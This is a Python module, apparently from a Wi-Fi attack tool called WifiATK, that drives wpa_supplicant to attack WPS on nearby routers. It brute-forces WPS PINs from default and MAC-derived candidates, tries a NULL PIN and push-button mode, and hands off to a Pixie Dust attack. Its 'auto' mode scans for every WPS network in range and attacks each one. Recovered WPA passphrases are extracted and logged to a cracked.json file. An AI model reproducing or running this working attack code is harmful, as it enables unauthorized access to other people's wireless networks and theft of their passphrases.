"""Native WPS backend built on wpa_supplicant's control interface.

No vendored engine and no fake progress: every attempt is a real
``wps_pin`` or ``wps_pbc`` command sent to wpa_supplicant.
"""

import csv
import html
import json
import os
import re
import time
from dataclasses import dataclass
from pathlib import Path

from . import config as cfgmod
from .system import CommandResult, is_root, run, run_root, which

MODES = ("brute", "pbc", "pixie", "auto")

DEFAULT_TIMEOUT = 45
PBC_TIMEOUT = 120

CTRL_DIRS = (
    "/data/misc/wifi/sockets",
    "/data/vendor/wifi/wpa/sockets",
    "/data/vendor/wifi/sockets",
    "/data/data/com.termux/files/usr/var/run/wpa_supplicant",
)

COMMON_FIRST7 = (
    "1234567",
    "0000000",
    "1111111",
    "2222222",
    "3333333",
    "4444444",
    "5555555",
    "6666666",
    "7777777",
    "8888888",
    "9999999",
)


@dataclass
class Backend:
    iface: str
    ctrl_dir: str = ""
    started: bool = False
    error: str = ""

    @property
    def ok(self):
        return bool(self.ctrl_dir) and not self.error


@dataclass
class WpsResult:
    ok: bool = False
    pin: str = ""
    psk: str = ""
    ssid: str = ""
    error: str = ""
    attempts: int = 0
    backend: str = ""
    log: str = ""
    command: str = ""
    report: str = ""

    def as_dict(self):
        return {
            "ok": self.ok,
            "pin": self.pin,
            "psk": self.psk,
            "ssid": self.ssid,
            "error": self.error,
            "attempts": self.attempts,
            "backend": self.backend,
            "log": self.log,
            "command": self.command,
            "report": self.report,
        }


def wps_checksum(first7):
    """Return the WPS checksum digit for the first seven PIN digits."""
    digits = re.sub(r"\D", "", str(first7))
    if len(digits) != 7:
        raise ValueError("WPS checksum needs exactly seven digits")
    total = 0
    for digit in digits:
        value = int(digit)
        total += value * (3 if value % 2 else 1)
    return (10 - total % 10) % 10


def make_pin(first7):
    digits = re.sub(r"\D", "", str(first7))
    if len(digits) != 7:
        return ""
    return digits + str(wps_checksum(digits))


def normalize_pin(pin):
    digits = re.sub(r"\D", "", str(pin or ""))
    if len(digits) == 7:
        return make_pin(digits)
    if len(digits) != 8:
        return ""
    try:
        if wps_checksum(digits[:7]) != int(digits[7]):
            return ""
    except ValueError:
        return ""
    return digits


def pin_candidates(bssid="", ssid="", explicit=None, limit=20):
    """Build a short list of valid WPS PINs: defaults and MAC-derived ones."""
    if explicit:
        pin = normalize_pin(explicit)
        return [pin] if pin else []
    candidates = []

    def add(first7):
        pin = make_pin(first7)
        if pin and pin not in candidates:
            candidates.append(pin)

    for first7 in COMMON_FIRST7:
        add(first7)

    mac = re.sub(r"[^0-9A-Fa-f]", "", bssid or "")
    if len(mac) == 12:
        value = int(mac, 16)
        for offset in (0, 1, 7, 8, 14):
            add(str((value + offset) % 10_000_000).zfill(7))
        add(str((int(mac[-6:], 16)) % 10_000_000).zfill(7))

    suffix = re.search(r"(\d{4,7})$", ssid or "")
    if suffix:
        add(suffix.group(1).zfill(7)[-7:])

    return candidates[: max(1, int(limit or 20))]


def wpa_cli_path():
    return which("wpa_cli")


def wpa_supplicant_path():
    return which("wpa_supplicant")


def _ctrl_dirs():
    dirs = []
    env = os.environ.get("WIFIATK_WPA_CTRL")
    if env:
        dirs.append(env)
    try:
        configured = cfgmod.load_config().get("wpa_ctrl")
    except OSError:
        configured = ""
    if configured:
        dirs.append(configured)
    dirs.extend(CTRL_DIRS)
    dirs.append(str(cfgmod.data_dir() / "wpa"))
    seen = set()
    result = []
    for path in dirs:
        if path and path not in seen:
            seen.add(path)
            result.append(path)
    return result


def _cli(iface, args, ctrl_dir="", timeout=15):
    binary = wpa_cli_path()
    if not binary:
        return CommandResult([], 127, error="wpa_cli not installed")
    command = [binary]
    if ctrl_dir:
        command.extend(["-p", ctrl_dir])
    command.extend(["-i", iface] + [str(arg) for arg in args])
    if is_root():
        return run(command, timeout=timeout)
    return run_root(command, timeout=timeout)


def status(iface, ctrl_dir=""):
    result = _cli(iface, ["status"], ctrl_dir, timeout=8)
    if not result.ok:
        return ""
    return result.stdout or ""


def find_ctrl_dir(iface):
    for directory in _ctrl_dirs():
        text = status(iface, directory)
        if "wpa_state=" in text:
            return directory
    return ""


def ensure_backend(iface):
    ctrl_dir = find_ctrl_dir(iface)
    if ctrl_dir:
        return Backend(iface, ctrl_dir=ctrl_dir)
    binary = wpa_supplicant_path()
    if not binary:
        return Backend(iface, error="wpa_supplicant is not installed")
    cfgmod.ensure_dirs()
    ctrl_dir = str(cfgmod.data_dir() / "wpa")
    Path(ctrl_dir).mkdir(parents=True, exist_ok=True)
    try:
        Path(ctrl_dir).chmod(0o700)
    except OSError:
        pass
    conf = Path(ctrl_dir) / "wpa_supplicant.conf"
    conf.write_text(
        "ctrl_interface=DIR={} GROUP=0\nupdate_config=0\n".format(ctrl_dir),
        encoding="utf-8",
    )
    pid = Path(ctrl_dir) / "wpa_supplicant.pid"
    log = cfgmod.log_dir() / "wpa_supplicant.log"
    errors = []
    for driver in ("nl80211", None):
        command = [binary, "-B", "-i", iface, "-c", str(conf), "-P", str(pid), "-f", str(log)]
        if driver:
            command.extend(["-D", driver])
        result = run_root(command, timeout=30)
        if result.code == 0:
            break
        errors.append((result.stderr or result.stdout or result.error or "failed").strip())
    else:
        detail = errors[-1] if errors else "wpa_supplicant failed"
        return Backend(iface, error="could not start wpa_supplicant: " + detail[-300:])
    for _ in range(20):
        found = find_ctrl_dir(iface)
        if found:
            return Backend(iface, ctrl_dir=found, started=True)
        time.sleep(0.5)
    return Backend(iface, error="wpa_supplicant started but no control socket was found")


def disconnect(iface, ctrl_dir):
    _cli(iface, ["disconnect"], ctrl_dir, timeout=5)
    _cli(iface, ["wps_cancel"], ctrl_dir, timeout=5)


def current_psk(iface, ctrl_dir):
    result = _cli(iface, ["list_networks"], ctrl_dir, timeout=8)
    network_ids = []
    for line in (result.stdout or "").splitlines():
        if not line or line.startswith("network id"):
            continue
        parts = line.split("\t")
        if parts and parts[0].isdigit():
            network_ids.append(parts[0])
    for network_id in reversed(network_ids):
        info = _cli(iface, ["get_network", network_id], ctrl_dir, timeout=8)
        psk = ""
        ssid = ""
        for line in (info.stdout or "").splitlines():
            if line.startswith("psk="):
                psk = line.split("=", 1)[1].strip().strip('"')
            elif line.startswith("ssid="):
                ssid = line.split("=", 1)[1].strip().strip('"')
        if psk:
            return psk, ssid
    return "", ""


def _wait_for_success(iface, ctrl_dir, timeout, on_line=None):
    deadline = time.time() + max(0.1, timeout)
    last = ""
    while time.time() < deadline:
        text = status(iface, ctrl_dir)
        state = ""
        for line in text.splitlines():
            if line.startswith("wpa_state="):
                state = line.split("=", 1)[1].strip()
                break
        if state and state != last:
            last = state
            if on_line:
                on_line("[i] wpa_state={}".format(state))
        if state == "COMPLETED":
            psk, ssid = current_psk(iface, ctrl_dir)
            return True, psk, ssid, ""
        time.sleep(1)
    return False, "", "", "timeout waiting for WPS completion"


def try_pin(iface, bssid, pin, timeout=DEFAULT_TIMEOUT, backend=None, on_line=None):
    backend = backend or ensure_backend(iface)
    if not backend.ok:
        return WpsResult(pin=pin, error=backend.error)
    disconnect(iface, backend.ctrl_dir)
    result = _cli(iface, ["wps_pin", bssid, pin], backend.ctrl_dir, timeout=15)
    text = ((result.stdout or "") + "\n" + (result.stderr or "")).strip()
    if result.code != 0 or "OK" not in text.upper():
        return WpsResult(pin=pin, error="wps_pin failed: " + text[-300:], backend=backend.ctrl_dir)
    ok, psk, ssid, error = _wait_for_success(iface, backend.ctrl_dir, timeout, on_line=on_line)
    if ok:
        return WpsResult(ok=True, pin=pin, psk=psk, ssid=ssid, backend=backend.ctrl_dir)
    return WpsResult(pin=pin, error=error, backend=backend.ctrl_dir)


def try_pbc(iface, bssid="", timeout=PBC_TIMEOUT, backend=None, on_line=None):
    backend = backend or ensure_backend(iface)
    if not backend.ok:
        return WpsResult(error=backend.error)
    disconnect(iface, backend.ctrl_dir)
    args = ["wps_pbc"] + ([bssid] if bssid else [])
    result = _cli(iface, args, backend.ctrl_dir, timeout=15)
    text = ((result.stdout or "") + "\n" + (result.stderr or "")).strip()
    if result.code != 0 or "OK" not in text.upper():
        return WpsResult(error="wps_pbc failed: " + text[-300:], backend=backend.ctrl_dir)
    ok, psk, ssid, error = _wait_for_success(iface, backend.ctrl_dir, timeout, on_line=on_line)
    if ok:
        return WpsResult(ok=True, psk=psk, ssid=ssid, backend=backend.ctrl_dir)
    return WpsResult(error=error, backend=backend.ctrl_dir)


def wps_cli_support():
    """Return the WPS commands listed by wpa_cli help."""
    binary = wpa_cli_path()
    if not binary:
        return []
    result = run([binary, "help"], timeout=8)
    text = (result.stdout or "") + "\n" + (result.stderr or "")
    return [name for name in ("wps_pin", "wps_pbc") if name in text]


def backend_state(iface="wlan0"):
    if not wpa_cli_path():
        return "fail", "wpa_cli is not installed"
    ctrl_dir = find_ctrl_dir(iface)
    if ctrl_dir:
        return "ok", "wpa_supplicant control socket: {}".format(ctrl_dir)
    if wpa_supplicant_path():
        return "warn", "wpa_supplicant installed; no control socket yet (starts on the first attack)"
    return "fail", "wpa_supplicant is not installed"


def backend_status(iface="wlan0"):
    state, detail = backend_state(iface)
    return state != "fail", detail


def dry_run_command(iface, bssid, mode, options):
    if mode == "pbc":
        return "wpa_cli -i {} wps_pbc {}".format(iface, bssid or "").strip()
    if mode in ("brute", "auto"):
        pin = normalize_pin(options.get("pin")) if options.get("pin") else ""
        if pin:
            return "wpa_cli -i {} wps_pin {} {}".format(iface, bssid, pin)
        count = len(pin_candidates(bssid, "", None, options.get("max_attempts") or 20))
        if options.get("null_pin"):
            return "wpa_cli -i {} wps_pin {} ''  # NULL PIN, then {} candidates".format(iface, bssid, count)
        return "wpa_cli -i {} wps_pin {} <pin>  # {} candidates".format(iface, bssid, count)
    if mode == "pixie":
        return "wpa_supplicant -K -d ... + wpa_cli wps_reg {} <pin> + pixiewps".format(bssid)
    return "native WPS backend"


def demo_lines(network, mode):
    ssid = getattr(network, "ssid", "") or "(hidden)"
    bssid = getattr(network, "bssid", "") or ""
    lines = [
        "[i] DEMO: native WPS backend",
        "[i] Target: {} ({})".format(ssid, bssid),
    ]
    if mode == "pbc":
        lines.extend(
            [
                "[i] wps_pbc sent",
                "[+] CRACKED: WPS PBC (demo)",
                "[+] PSK: demo-passphrase",
            ]
        )
    elif mode == "pixie":
        lines.extend(
            [
                "[i] wpa_supplicant WPS exchange + pixiewps",
                "[+] CRACKED: Pixie Dust (demo)",
                "[+] PSK: demo-passphrase",
            ]
        )
    else:
        lines.extend(
            [
                "[i] Trying PIN 12345670",
                "[+] CRACKED: WPS PIN 12345670 (demo)",
                "[+] PSK: demo-passphrase",
            ]
        )
    return lines


def save_result(result, network, mode, options=None):
    options = options or {}
    cfgmod.ensure_dirs()
    stamp = time.strftime("%Y%m%d-%H%M%S")
    base = cfgmod.reports_dir() / "wifiatk-{}".format(stamp)
    data = {
        "engine": "native-wpa_supplicant",
        "mode": mode,
        "ssid": getattr(network, "ssid", "") or result.ssid,
        "bssid": getattr(network, "bssid", ""),
        "pin": result.pin,
        "psk": result.psk,
        "ok": result.ok,
        "attempts": result.attempts,
        "backend": result.backend,
        "date": time.strftime("%Y-%m-%d %H:%M:%S"),
    }
    json_path = base.with_suffix(".json")
    json_path.write_text(json.dumps(data, indent=2, ensure_ascii=False), encoding="utf-8")
    if options.get("html_report") or options.get("report_format") == "html":
        html_path = base.with_suffix(".html")
        rows = "".join(
            "<tr><th>{}</th><td>{}</td></tr>".format(html.escape(str(key)), html.escape(str(value)))
            for key, value in data.items()
        )
        html_path.write_text(
            "<!doctype html><meta charset='utf-8'><title>WifiATK report</title>"
            "<h1>WifiATK WPS report</h1><table>{}</table>".format(rows),
            encoding="utf-8",
        )
    if options.get("report_format") == "txt":
        (base.with_suffix(".txt")).write_text(
            "\n".join("{}: {}".format(key, value) for key, value in data.items()),
            encoding="utf-8",
        )
    if options.get("report_format") == "csv":
        with base.with_suffix(".csv").open("w", encoding="utf-8", newline="") as handle:
            writer = csv.DictWriter(handle, fieldnames=list(data))
            writer.writeheader()
            writer.writerow(data)
    cracked_path = cfgmod.reports_dir() / "cracked.json"
    entries = []
    try:
        loaded = json.loads(cracked_path.read_text(encoding="utf-8"))
        if isinstance(loaded, list):
            entries = loaded
    except (OSError, ValueError):
        entries = []
    entries.append(
        {
            "bssid": data["bssid"],
            "essid": data["ssid"],
            "pin": data["pin"],
            "psk": data["psk"],
            "date": data["date"],
        }
    )
    cracked_path.write_text(json.dumps(entries, indent=2, ensure_ascii=False), encoding="utf-8")
    return str(json_path)


def run_attack(iface, network, mode, options=None, on_line=None, dry_run=False, demo=False):
    options = options or {}
    bssid = getattr(network, "bssid", "") or ""
    ssid = getattr(network, "ssid", "") or ""

    if demo:
        for line in demo_lines(network, mode):
            if on_line:
                on_line(line)
        return WpsResult(ok=True, pin="12345670", psk="demo-passphrase", ssid=ssid)

    if dry_run:
        return WpsResult(command=dry_run_command(iface, bssid, mode, options))

    if mode == "pixie":
        from . import pixie

        result = pixie.run_pixie(iface, network, options, on_line=on_line)
        if result.ok:
            result.report = save_result(result, network, mode, options)
        return result

    if mode == "auto":
        from .system import scan_networks

        if on_line:
            on_line("[i] scanning for WPS networks")
        scanned = scan_networks(iface)
        targets = [item for item in scanned.networks if item.wps]
        if not targets:
            return WpsResult(error="no WPS networks found")
        last = WpsResult(error="no WPS network accepted a PIN")
        for target in targets:
            if on_line:
                on_line("[i] target: {} ({})".format(target.ssid or "(hidden)", target.bssid))
            last = run_attack(iface, target, "brute", options, on_line=on_line)
            if last.ok:
                return last
        return last

    if mode == "pbc":
        timeout = float(options.get("timeout") or PBC_TIMEOUT)
        result = try_pbc(iface, bssid, timeout=timeout, on_line=on_line)
        if result.ok:
            result.report = save_result(result, network, mode, options)
        return result

    pins = pin_candidates(bssid, ssid, options.get("pin"), options.get("max_attempts") or 20)
    if options.get("null_pin"):
        pins = [""] + pins
    if not pins:
        return WpsResult(error="invalid WPS PIN")
    backend = ensure_backend(iface)
    if not backend.ok:
        return WpsResult(error=backend.error)
    delay = max(0.0, float(options.get("delay") or 2))
    timeout = float(options.get("timeout") or DEFAULT_TIMEOUT)
    last = WpsResult(backend=backend.ctrl_dir)
    for index, pin in enumerate(pins, start=1):
        if on_line:
            on_line("[i] PIN {}/{}: {}".format(index, len(pins), pin))
        result = try_pin(iface, bssid, pin, timeout=timeout, backend=backend, on_line=on_line)
        result.attempts = index
        last = result
        if result.ok:
            result.report = save_result(result, network, mode, options)
            return result
        if on_line and result.error:
            on_line("[!] {}: {}".format(pin, result.error))
        lowered = (result.error or "").lower()
        if any(word in lowered for word in ("not supported", "unsupported", "no wps", "wps is not")):
            break
        if any(word in lowered for word in ("locked", "lockout", "wps lock")):
            last.error = "WPS is locked: " + (result.error or "wait for the lockout timer")
            break
        if index < len(pins):
            time.sleep(delay)
    last.attempts = len(pins)
    return last
